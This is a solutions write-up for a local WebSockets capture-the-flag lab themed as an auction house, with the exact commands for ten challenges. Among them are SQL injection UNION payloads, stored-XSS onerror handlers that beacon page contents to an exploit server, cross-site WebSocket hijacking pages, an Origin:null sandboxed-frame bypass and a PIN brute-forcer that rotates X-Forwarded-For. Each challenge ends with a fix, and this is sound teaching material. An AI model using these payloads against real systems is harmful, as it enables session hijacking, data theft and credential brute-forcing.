# Solutions · WebSockets (Paddle)

Spoilers. Flags are random for every new container, so this file shows the messages that get
each one. `tests/solve.py` does the same.

Paddle: `http://127.0.0.1:8440` · its lines: `ws://127.0.0.1:8440/ws`, `/ws/phone`, `/ws/till` · Exploit server: `http://localhost:8441`

Run this once, from the root of the repository. It remembers where the repository is, moves
to a scratch folder, registers a bidder (the cookies are in `me.txt`) and defines the helpers.

```bash
REPO=$PWD
B=http://127.0.0.1:8440; W=ws://127.0.0.1:8440; E=http://localhost:8441
cd "$(mktemp -d)"
curl -s -o /dev/null -c me.txt "$B/join" -d "username=me$RANDOM" -d 'password=Thursday-2026x'
C="pd_session=$(grep pd_session_compat me.txt | cut -f7)"
flag() { grep -o 'FLAG{[^}]*}' | sort -u; }
ws() { python3 "$REPO/labs/websockets/scripts/ws.py" "$@"; }
log() { curl -s "$E/_/state.json"; }
send() {
  curl -s -o /dev/null "$E/_/clear" -d ''
  curl -s -o /dev/null "$E/_/save" -d 'path=/go' --data-urlencode "body@$2"
  curl -s -o /dev/null "$E/_/deliver" -d "victim=$1" -d 'path=/go'
  sleep 9
}
```

`ws LINE MESSAGE...` opens a line, sends each message and prints what comes back; headers of
the handshake go in with `-H`. `$C` is my session as a `Cookie` header. `send WHO FILE` stores
a page on the exploit server, sends somebody to it and waits for the visit. `log` prints what
reached the exploit server and `flag` keeps the flags of whatever is piped into it.

| # | Challenge | The mistake | What gets it |
|---|-----------|-------------|--------------|
| 1 | Not on the page | the room has types the page never sends | `help`, then `consignor` |
| 2 | The porters' board | the page is guarded, the room is not | `join` `porters`, with no cookie |
| 3 | Somebody's invoice | an invoice is fetched by number alone | `invoice` 2206 |
| 4 | The reserves | the role comes from the `hello` | `role: auctioneer` |
| 5 | As you type | the filter is in front of the page only | `UNION SELECT` in `search` |
| 6 | Ask the desk | the clerk's page writes questions with `innerHTML` | a tag in `ask` |
| 7 | Ottoline's locker | a cookie as session and no Origin check | a page of mine opens the line |
| 8 | The telephone line | `Origin: null` is let in | a sandboxed frame |
| 9 | Four digits | the lock follows `X-Forwarded-For` | a new address every three PINs |
| 10 | The strong room | the desk's XSS runs on Paddle itself | ticket, line and float from the clerk's page |

---

## 1 · Not on the page

```bash
ws "$W/ws" '{"type":"anything"}' '{"type":"help"}' | cut -c1-240
ws "$W/ws" '{"type":"consignor","lot":7}' | flag
```

`saleroom.js` sends `hello`, `watch`, `bid`, `search` and `ask`. An unknown type is answered
with "ask for help", and `help` lists twelve. `consignor` is for the cataloguers; the room
does not ask who is asking.

**Fix:** what a client never sends still has to be authorized when somebody does send it.

## 2 · The porters' board

```bash
curl -s -o /dev/null -w '%{http_code}\n' "$B/porters"
ws "$W/ws" '{"type":"join","room":"porters"}' | flag
```

`/porters` sends anybody who is not staff to the sign-in. The board itself arrives over the
saleroom line, as the public `porters.js` shows, and the line lets anybody join any room:
no cookie was sent here at all.

**Fix:** the check belongs where the data is handed out. A page is not a guard.

## 3 · Somebody's invoice

```bash
curl -s -b me.txt "$B/account" | grep -o 'data-numbers="[0-9,]*"'
for n in $(seq 2201 2210); do ws "$W/ws" -H "Cookie: $C" "{\"type\":\"invoice\",\"number\":$n}"; done | flag
```

My invoice has a number, and `account.js` asks for it by that number. The line checks that I
am a bidder and not that the invoice is mine. The numbers are consecutive.

**Fix:** `WHERE number = ? AND bidder_id = ?`, with the bidder of the connection.

## 4 · The reserves

```bash
ws "$W/ws" '{"type":"reserves"}'
ws "$W/ws" '{"type":"hello","role":"auctioneer"}' '{"type":"reserves"}' | flag
```

The first thing the page says is `{"type":"hello","role":"bidder"}`, and the room keeps the
role it was told. Nothing else decides who the auctioneer is.

**Fix:** a role comes from the session, never from the message.

## 5 · As you type

```bash
curl -s -o /dev/null -w '%{http_code}\n' -G "$B/catalogue" --data-urlencode "q=clock' AND 1=1-- "
ws "$W/ws" "{\"type\":\"search\",\"q\":\"zzz%' UNION SELECT 1, group_concat(sql, ' '), 3 FROM sqlite_master-- \"}" | grep -o 'CREATE TABLE sellers[^"]*'
ws "$W/ws" "{\"type\":\"search\",\"q\":\"zzz%' UNION SELECT lot, name, bank_reference FROM sellers-- \"}" | flag
```

The web page answers 403 to a quote: a filter was put in front of it. The search box of the
saleroom sends the same words to the same query over the line, where there is no filter.
The query is `... WHERE title LIKE '%words%'` in SQLite and three columns come back, so a
`UNION` with three columns shows the rest of the file.

**Fix:** bind the parameter. A filter in front of one door does nothing for the other.

## 6 · Ask the desk

```bash
curl -s -o /dev/null "$E/_/clear" -d ''
ws "$W/ws" -H "Cookie: $C" "{\"type\":\"ask\",\"text\":\"Is lot 7 still in? <img src=x onerror=\\\"navigator.sendBeacon('$E/desk', document.getElementById('cabinet').textContent)\\\">\"}"
sleep 14
log | flag
```

The form in the saleroom is a text box, but the question travels as a message and the line
stores it as it comes. `desk.js` (public, though `/desk` is not) writes each question into
the clerk's page with `innerHTML`. Nell comes to her desk a few seconds after the question,
the image fails to load, and its handler sends me the code that is on her page.

**Fix:** `textContent` on the clerk's page, and validation on the server.

## 7 · Ottoline's locker

```bash
cat > hijack.html <<END
<!doctype html>
<h1>Loading the results...</h1>
<script>
const line = new WebSocket('$W/ws');
line.onopen = () => line.send(JSON.stringify({type: 'inbox'}));
line.onmessage = event => navigator.sendBeacon('/inbox', event.data);
</script>
END
send ottoline hijack.html
log | flag
```

A WebSocket is not subject to CORS. My page asks Ottoline's browser to open Paddle's line;
the browser adds her `pd_session` cookie to the handshake, because it is `SameSite=None`, and
the room never looks at the `Origin` header, which says `http://localhost:8441`. From then on
my script is Ottoline on that line.

**Fix:** check `Origin` at the handshake, and do not let the session cookie travel from other
sites.

## 8 · The telephone line

```bash
ws "$W/ws/phone" -H "Origin: $E"
ws "$W/ws/phone" -H 'Origin: null' '{"type":"hello"}' | cut -c1-120
cat > null.html <<END
<!doctype html>
<iframe sandbox="allow-scripts" srcdoc="<script>
  const line = new WebSocket('$W/ws/phone');
  line.onopen = () => line.send(JSON.stringify({type: 'line'}));
  line.onmessage = event => parent.postMessage(event.data, '*');
</script>"></iframe>
<script>onmessage = event => navigator.sendBeacon('/line', event.data)</script>
END
send leopold null.html
log | flag
```

This line does check: my site gets a 403. It lets in a handshake with no `Origin` (the
telephone bidders' program) and one that says `null`. A page inside a sandboxed frame
without `allow-same-origin` has no origin, and its requests say exactly that. The cookie
still travels. The frame hands each message to the page around it, which sends it to me.

**Fix:** an exact list of origins, without `null`. A desktop program can carry a token.

## 9 · Four digits

```bash
ws "$W/ws" '{"type":"unlock","paddle":41,"pin":"0000"}' '{"type":"unlock","paddle":41,"pin":"0001"}'
python3 - "$REPO/labs/websockets/scripts" <<'END' | flag
import random, sys
sys.path.insert(0, sys.argv[1])
from ws import Line
start = random.randrange(1 << 24)
for first in range(0, 10000, 3):
    address = (start + first // 3) % (1 << 24)
    line = Line('ws://127.0.0.1:8440/ws', {'X-Forwarded-For': '10.%d.%d.%d' % (address >> 16, address >> 8 & 255, address & 255)})
    for pin in range(first, min(first + 3, 10000)):
        answer = line.ask({'type': 'unlock', 'paddle': 41, 'pin': '%04d' % pin})
        if answer['type'] == 'unlocked':
            print(pin, answer['commission'])
            raise SystemExit
    line.close()
END
```

The answer to a wrong PIN says how many tries are left "from 172.x.x.x" or wherever the
line believes I am. The line sits behind the web server and takes the address from the
first name in `X-Forwarded-For`, a header that I can start in my own handshake. Three PINs
per address, a new address every time: ten thousand PINs are a few seconds.

**Fix:** count per paddle, not per address, and take the address from the connection or
from the last hop the proxy added.

## 10 · The strong room

```bash
ws "$W/ws/till" -H "Origin: $B" -H "Cookie: $C"
curl -s "$B/assets/till.js" | grep -c 'till/ticket'
curl -s -o /dev/null "$E/_/clear" -d ''
J="fetch('/till/ticket').then(r=>r.json()).then(t=>{const w=new WebSocket('ws://'+location.host+'/ws/till');w.onopen=()=>w.send(JSON.stringify({type:'ticket',ticket:t.ticket}));w.onmessage=e=>{JSON.parse(e.data).type==='open'?w.send(JSON.stringify({type:'float'})):navigator.sendBeacon('$E/till',e.data)}})"
ws "$W/ws" -H "Cookie: $C" "{\"type\":\"ask\",\"text\":\"<img src=x onerror=\\\"$J\\\">\"}"
sleep 14
log | flag
```

The till's line wants the staff cookie (`Lax`: it does not leave Paddle), Paddle's own
origin and a ticket from `/till/ticket`, good once. Nothing of mine has those. The clerk's
browser, on her desk page, has all three, and challenge 6 already runs my script there.
`till.js` is public and shows the conversation: fetch a ticket, open the line, send the
ticket, wait for `open`, ask for the `float`. The script does the same and sends me the
answer.

**Fix:** the till is fine. The desk is what has to be fixed: one XSS on an origin undoes
every defence that relies on being that origin.
